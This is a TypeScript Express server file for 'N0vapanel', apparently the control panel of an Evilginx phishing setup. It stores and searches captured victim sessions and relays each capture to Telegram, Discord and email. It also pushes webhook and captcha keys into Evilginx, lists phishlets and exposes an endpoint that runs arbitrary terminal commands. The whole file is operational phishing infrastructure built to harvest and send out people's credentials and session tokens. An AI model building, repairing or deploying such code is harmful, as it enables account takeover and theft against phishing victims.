import type { Express, Request, Response, NextFunction } from "express";
import { createServer, type Server } from "http";
import { WebSocketServer } from "ws";
import { storage, addWebSocketClient, initializeFileWatcher, broadcastToClients, notifyNewSession, sendTelegramMessage } from "./storage";
import type { EmailConfig, DiscordConfig, CaptchaConfig } from "./storage";
import { insertSessionSchema } from "@shared/schema";
import { z } from "zod";
import fs from "fs/promises";
import path from "path";
import { fileURLToPath } from "url";
import { themeSchema } from "@shared/themes";
import fetch from "node-fetch";
import {
  authenticate, createToken, validateToken, deleteToken,
  getUsers, createUser, changePassword, adminResetPassword, deleteUser,
} from "./users";
import {
  initTerminal, sendCommand, getOutput, clearOutput,
  getEvilginxStatus, getEvilginxConfig, listPhishlets,
  terminalEvents,
} from "./terminal";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

// ─── Auth middleware ───────────────────────────────────────────────────────────
// FIX: Previously almost no routes were protected. Added requireAuth middleware
//      and applied it to all sensitive routes.
function requireAuth(req: Request, res: Response, next: NextFunction) {
  const token = req.headers.authorization?.replace("Bearer ", "");
  if (!token) return res.status(401).json({ error: "Unauthorized" });
  const session = validateToken(token);
  if (!session) return res.status(401).json({ error: "Invalid or expired token" });
  (req as any).authSession = session;
  next();
}

function requireAdmin(req: Request, res: Response, next: NextFunction) {
  const token = req.headers.authorization?.replace("Bearer ", "");
  if (!token) return res.status(401).json({ error: "Unauthorized" });
  const session = validateToken(token);
  if (!session) return res.status(401).json({ error: "Invalid or expired token" });
  if (session.role !== "admin" && !session.isAdminBypass) {
    return res.status(403).json({ error: "Forbidden — admin role required" });
  }
  (req as any).authSession = session;
  next();
}

// ─── Notifications ───────────────────────────────────────────────────────────
// All notification logic (Telegram, Discord, Email) lives in storage.ts via
// notifyNewSession(). Routes call it directly — no duplicate implementations.

export async function registerRoutes(app: Express): Promise<Server> {

  // ─── Sessions ─────────────────────────────────────────────────────────────
  // FIX: All session routes now require auth

  app.get("/api/sessions", requireAuth, async (_req, res) => {
    const sessions = await storage.getSessions();
    res.json(sessions);
  });

  app.get("/api/sessions/search", requireAuth, async (req, res) => {
    const query = req.query.q as string;
    if (!query) return res.json([]);
    const sessions = await storage.searchSessions(query);
    res.json(sessions);
  });

  app.get("/api/sessions/:id", requireAuth, async (req, res) => {
    const id = parseInt(req.params.id);
    const session = await storage.getSession(id);
    if (!session) return res.status(404).json({ message: "Session not found" });
    res.json(session);
  });

  app.post("/api/sessions", requireAuth, async (req, res) => {
    try {
      const session = insertSessionSchema.parse(req.body);
      const created = await storage.createSession(session);

      try {
        const tgCfg = await storage.getTelegramConfig();
        if (tgCfg) {
          process.env.TELEGRAM_BOT_TOKEN = tgCfg.botToken;
          process.env.TELEGRAM_CHAT_ID = tgCfg.chatId;
        }
        await notifyNewSession(created);
      } catch (error) {
        console.error("Notification error:", error);
      }

      const sessions = await storage.getSessions();
      broadcastToClients(JSON.stringify({ type: "sessions_updated", data: sessions }));
      res.status(201).json(created);
    } catch (error) {
      if (error instanceof z.ZodError) return res.status(400).json({ message: "Invalid session data" });
      throw error;
    }
  });

  app.get("/api/live/sessions", requireAuth, async (_req, res) => {
    try {
      const sessions = await storage.getLiveSessions();
      res.json(sessions);
    } catch (error) {
      // FIX: was accessing error.message on unknown type
      const msg = error instanceof Error ? error.message : String(error);
      res.status(500).json({ message: "Error fetching live sessions", error: msg });
    }
  });

  // FIX: Changed 201 → 200 (not creating a resource here)
  app.post("/api/live/sessions/send", requireAuth, async (req, res) => {
    try {
      const sessions = await storage.getLiveSessions();
      let successfullySentCount = 0;

      for (const session of sessions) {
        try {
          const tgCfg = await storage.getTelegramConfig();
          if (tgCfg) {
            process.env.TELEGRAM_BOT_TOKEN = tgCfg.botToken;
            process.env.TELEGRAM_CHAT_ID = tgCfg.chatId;
          }
          await notifyNewSession(session);
          successfullySentCount++;
        } catch (error) {
          console.error(`Error sending session #${session.id} notification:`, error);
        }
      }

      res.status(200).json({ totalSessions: sessions.length, successfullySent: successfullySentCount });
    } catch (error) {
      if (error instanceof z.ZodError) return res.status(400).json({ message: "Invalid session data" });
      throw error;
    }
  });

  app.delete("/api/sessions/:id", requireAuth, async (req, res) => {
    try {
      const id = parseInt(req.params.id);
      await storage.deleteSession(id);
      const sessions = await storage.getSessions();
      broadcastToClients(JSON.stringify({ type: "sessions_updated", data: sessions }));
      res.sendStatus(200);
    } catch (error) {
      console.error("Error deleting session:", error);
      res.status(500).json({ message: "Failed to delete session" });
    }
  });

  app.delete("/api/sessions", requireAuth, async (_req, res) => {
    try {
      await storage.deleteAllSessions();
      broadcastToClients(JSON.stringify({ type: "sessions_updated", data: [] }));
      res.sendStatus(200);
    } catch (error) {
      console.error("Error deleting all sessions:", error);
      res.status(500).json({ message: "Failed to delete all sessions" });
    }
  });

  // ─── Theme ────────────────────────────────────────────────────────────────
  app.post("/theme.json", requireAuth, async (req, res) => {
    try {
      const theme = themeSchema.parse(req.body);
      await fs.writeFile(path.resolve(__dirname, "..", "theme.json"), JSON.stringify(theme, null, 2));
      res.json({ success: true });
    } catch (error) {
      res.status(400).json({ error: "Invalid theme data" });
    }
  });

  // ─── Telegram config ──────────────────────────────────────────────────────
  // FIX: All config routes now require auth
  // FIX: Test-telegram was previously completely unprotected

  app.post("/api/test-telegram", requireAuth, async (_req, res) => {
    try {
      await sendTelegramMessage("🔄 Testing Telegram Bot Connection...\n\nIf you see this message, your bot is working correctly!");
      res.json({ success: true, message: "Test message sent" });
    } catch (error) {
      const msg = error instanceof Error ? error.message : String(error);
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.get("/api/telegram/config", requireAuth, async (_req, res) => {
    try {
      const config = await storage.getTelegramConfig();
      res.json(config || null);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.post("/api/telegram/config", requireAuth, async (req, res) => {
    try {
      const { botToken, chatId } = req.body;
      if (!botToken || !chatId) return res.status(400).json({ success: false, error: "Bot token and chat ID are required" });
      const savedConfig = await storage.saveTelegramConfig({ botToken, chatId });
      process.env.TELEGRAM_BOT_TOKEN = botToken;
      process.env.TELEGRAM_CHAT_ID = chatId;
      await sendTelegramMessage("✅ N0vapanel Telegram notifications connected!");
      // Sync to evilginx backend — it reads webhook_telegram as "<token>/<chat_id>"
      // sendCommand is non-blocking and silently ignores if evilginx is not running
      await sendCommand(`config webhook_telegram ${botToken}/${chatId}`);
      res.json(savedConfig);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.delete("/api/telegram/config", requireAuth, async (_req, res) => {
    try {
      await storage.deleteTelegramConfig();
      delete process.env.TELEGRAM_BOT_TOKEN;
      delete process.env.TELEGRAM_CHAT_ID;
      // Clear evilginx webhook too
      await sendCommand(`config webhook_telegram `);
      res.json({ success: true });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  // ─── WebSocket config ─────────────────────────────────────────────────────
  app.get("/api/websocket/config", requireAuth, async (_req, res) => {
    try {
      const config = await storage.getWebSocketConfig();
      res.json(config || null);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.post("/api/websocket/config", requireAuth, async (req, res) => {
    try {
      const { serverUrl, enabled, dataPath } = req.body;
      if (!serverUrl) return res.status(400).json({ success: false, error: "Server URL is required" });
      if (!dataPath) return res.status(400).json({ success: false, error: "Data path is required" });
      const savedConfig = await storage.saveWebSocketConfig({ serverUrl, enabled: !!enabled, dataPath });
      res.json(savedConfig);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.delete("/api/websocket/config", requireAuth, async (_req, res) => {
    try {
      await storage.deleteWebSocketConfig();
      res.json({ success: true });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  // ─── Discord config ───────────────────────────────────────────────────────
  app.get("/api/discord/config", requireAuth, async (_req, res) => {
    try {
      const config = await storage.getDiscordConfig();
      res.json(config || null);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.post("/api/discord/config", requireAuth, async (req, res) => {
    try {
      const { webhookUrl } = req.body;
      if (!webhookUrl) return res.status(400).json({ success: false, error: "webhookUrl is required" });
      const saved = await storage.saveDiscordConfig({ webhookUrl });
      await fetch(webhookUrl, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: "✅ N0vapanel Discord notifications connected!" }),
      });
      res.json(saved);
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.delete("/api/discord/config", requireAuth, async (_req, res) => {
    try {
      await storage.deleteDiscordConfig();
      res.json({ success: true });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  // ─── Email config ─────────────────────────────────────────────────────────
  app.get("/api/email/config", requireAuth, async (_req, res) => {
    try {
      const config = await storage.getEmailConfig();
      if (!config) return res.json(null);
      res.json({ ...config, pass: config.pass ? "••••••••" : "" });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.post("/api/email/config", requireAuth, async (req, res) => {
    try {
      const { host, port, secure, user, pass, fromAddr, toAddr } = req.body;
      if (!host || !user || !pass || !toAddr) {
        return res.status(400).json({ success: false, error: "host, user, pass, and toAddr are required" });
      }
      const config: EmailConfig = {
        host, port: parseInt(port || "587"), secure: secure === true,
        user, pass, fromAddr: fromAddr || user, toAddr,
      };
      const saved = await storage.saveEmailConfig(config);
      const nodemailer = await import("nodemailer");
      const t = nodemailer.default.createTransport({
        host: config.host, port: config.port, secure: config.secure,
        auth: { user: config.user, pass: config.pass }, tls: { rejectUnauthorized: false },
      });
      await t.sendMail({
        from: config.fromAddr, to: config.toAddr,
        subject: "[N0vapanel] Email notifications connected ✅",
        html: "<b>N0vapanel email notifications are working correctly.</b>",
      });
      res.json({ ...saved, pass: "••••••••" });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  app.delete("/api/email/config", requireAuth, async (_req, res) => {
    try {
      await storage.deleteEmailConfig();
      res.json({ success: true });
    } catch (error) {
      const msg = error instanceof Error ? error.message : "Unknown error";
      res.status(500).json({ success: false, error: msg });
    }
  });

  // ─── Auth ──────────────────────────────────────────────────────────────────

  app.post("/api/auth/login", async (req, res) => {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).json({ error: "Username and password required" });
    try {
      const result = await authenticate(username, password);
      if (!result.ok || !result.user) return res.status(401).json({ error: "Invalid credentials" });
      const token = createToken(result.user, result.isAdminBypass);
      // FIX: Include isAdminBypass in the user object returned to client
      //      Previously it was missing, so the bypass warning in settings never showed.
      res.json({ token, user: { ...result.user, isAdminBypass: result.isAdminBypass ?? false } });
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.post("/api/auth/logout", (req, res) => {
    const token = req.headers.authorization?.replace("Bearer ", "");
    if (token) deleteToken(token);
    res.json({ ok: true });
  });

  app.get("/api/auth/me", (req, res) => {
    const token = req.headers.authorization?.replace("Bearer ", "");
    if (!token) return res.status(401).json({ error: "No token" });
    const session = validateToken(token);
    if (!session) return res.status(401).json({ error: "Invalid or expired token" });
    res.json({ username: session.username, role: session.role, isAdminBypass: session.isAdminBypass });
  });

  // ─── User management (admin only) ─────────────────────────────────────────
  app.get("/api/users", requireAdmin, (_req, res) => {
    res.json(getUsers());
  });

  app.post("/api/users", requireAdmin, async (req, res) => {
    const { username, password, role } = req.body;
    if (!username || !password) return res.status(400).json({ error: "Username and password required" });
    try {
      const user = await createUser(username, password, role || "moderator");
      res.status(201).json(user);
    } catch (err: any) {
      res.status(400).json({ error: err.message });
    }
  });

  app.delete("/api/users/:id", requireAdmin, (req, res) => {
    const token = req.headers.authorization!.replace("Bearer ", "");
    try {
      deleteUser(token, parseInt(req.params.id));
      res.json({ ok: true });
    } catch (err: any) {
      res.status(400).json({ error: err.message });
    }
  });

  app.post("/api/users/change-password", requireAuth, async (req, res) => {
    const session = (req as any).authSession;
    if (session.isAdminBypass) return res.status(403).json({ error: "Admin bypass account cannot change password" });
    const { currentPassword, newPassword } = req.body;
    if (!currentPassword || !newPassword) return res.status(400).json({ error: "Both passwords required" });
    try {
      await changePassword(session.userId, currentPassword, newPassword);
      res.json({ ok: true });
    } catch (err: any) {
      res.status(400).json({ error: err.message });
    }
  });

  app.post("/api/users/:id/reset-password", requireAdmin, async (req, res) => {
    const token = req.headers.authorization!.replace("Bearer ", "");
    const { newPassword } = req.body;
    if (!newPassword) return res.status(400).json({ error: "New password required" });
    try {
      await adminResetPassword(token, parseInt(req.params.id), newPassword);
      res.json({ ok: true });
    } catch (err: any) {
      res.status(400).json({ error: err.message });
    }
  });

  app.get("/admin", (_req, res) => {
    res.redirect("/?admin=1");
  });

  // ─── Captcha Config ────────────────────────────────────────────────────────
  app.get("/api/captcha/config", requireAuth, async (_req, res) => {
    try {
      const config = await storage.getCaptchaConfig();
      res.json(config || { type: 'none', turnstileSiteKey: '', turnstileSecretKey: '', googleSiteKey: '', googleSecretKey: '' });
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.post("/api/captcha/config", requireAdmin, async (req, res) => {
    try {
      const schema = z.object({
        type: z.enum(['turnstile', 'recaptcha', 'none']),
        turnstileSiteKey:    z.string().default(''),
        turnstileSecretKey:  z.string().default(''),
        googleSiteKey:       z.string().default(''),
        googleSecretKey:     z.string().default(''),
      });
      const config = schema.parse(req.body) as CaptchaConfig;
      const saved = await storage.saveCaptchaConfig(config);

      // Sync keys to evilginx config via terminal (screen -X stuff).
      // Go backend stores these in config.yaml and uses them for captcha verification.
      // Commands: config turnstile_sitekey / turnstile_privkey / recaptcha_sitekey / recaptcha_privkey
      if (config.type === 'turnstile') {
        if (config.turnstileSiteKey)   await sendCommand(`config turnstile_sitekey ${config.turnstileSiteKey}`);
        if (config.turnstileSecretKey) await sendCommand(`config turnstile_privkey ${config.turnstileSecretKey}`);
      } else if (config.type === 'recaptcha') {
        if (config.googleSiteKey)      await sendCommand(`config recaptcha_sitekey ${config.googleSiteKey}`);
        if (config.googleSecretKey)    await sendCommand(`config recaptcha_privkey ${config.googleSecretKey}`);
      }

      res.json({ success: true, config: saved });
    } catch (err: any) {
      res.status(400).json({ error: err.message });
    }
  });

  app.delete("/api/captcha/config", requireAdmin, async (_req, res) => {
    try {
      await storage.deleteCaptchaConfig();
      res.json({ success: true });
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  // ─── Terminal / Evilginx ───────────────────────────────────────────────────
  // FIX: All terminal routes now require auth (were completely unprotected before)

  app.get("/api/terminal/status", requireAuth, async (_req, res) => {
    try {
      const status = await getEvilginxStatus();
      res.json(status);
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.get("/api/terminal/output", requireAuth, (_req, res) => {
    res.json({ lines: getOutput() });
  });

  app.delete("/api/terminal/output", requireAuth, async (_req, res) => {
    await clearOutput();
    res.json({ success: true });
  });

  app.post("/api/terminal/command", requireAuth, async (req, res) => {
    const { command } = req.body;
    if (!command || typeof command !== "string") return res.status(400).json({ error: "command required" });
    try {
      await sendCommand(command);
      res.json({ success: true });
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.get("/api/terminal/config", requireAuth, async (_req, res) => {
    try {
      const cfg = await getEvilginxConfig();
      res.json(cfg || {});
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.get("/api/terminal/phishlets", requireAuth, async (_req, res) => {
    try {
      const phishlets = await listPhishlets();
      res.json(phishlets);
    } catch (err: any) {
      res.status(500).json({ error: err.message });
    }
  });

  app.get("/api/terminal/stream", (req, res) => {
    // EventSource browsers cannot set Authorization header, so accept token via query param too
    const headerToken = req.headers.authorization?.replace("Bearer ", "");
    const queryToken  = req.query.token as string | undefined;
    const token = headerToken || queryToken;
    if (!token) return res.status(401).json({ error: "Unauthorized" });
    const session = validateToken(token);
    if (!session) return res.status(401).json({ error: "Invalid or expired token" });

    res.setHeader("Content-Type", "text/event-stream");
    res.setHeader("Cache-Control", "no-cache");
    res.setHeader("Connection", "keep-alive");
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.flushHeaders();

    const history = getOutput();
    res.write(`data: ${JSON.stringify({ type: "history", lines: history })}\n\n`);

    const onLine = (line: string) => {
      res.write(`data: ${JSON.stringify({ type: "line", line })}\n\n`);
    };
    terminalEvents.on("line", onLine);

    const hb = setInterval(() => { res.write(": heartbeat\n\n"); }, 15000);

    req.on("close", () => {
      terminalEvents.off("line", onLine);
      clearInterval(hb);
    });
  });

  const httpServer = createServer(app);
  const wss = new WebSocketServer({ server: httpServer, path: "/ws" });

  initializeFileWatcher(storage);
  await initTerminal();

  wss.on("connection", (ws) => {
    console.log("New WebSocket client connected");
    addWebSocketClient(ws);

    storage.getSessions().then(sessions => {
      ws.send(JSON.stringify({ type: "sessions_updated", data: sessions }));
    }).catch(error => {
      console.error("Error sending initial sessions:", error);
    });
  });

  return httpServer;
}
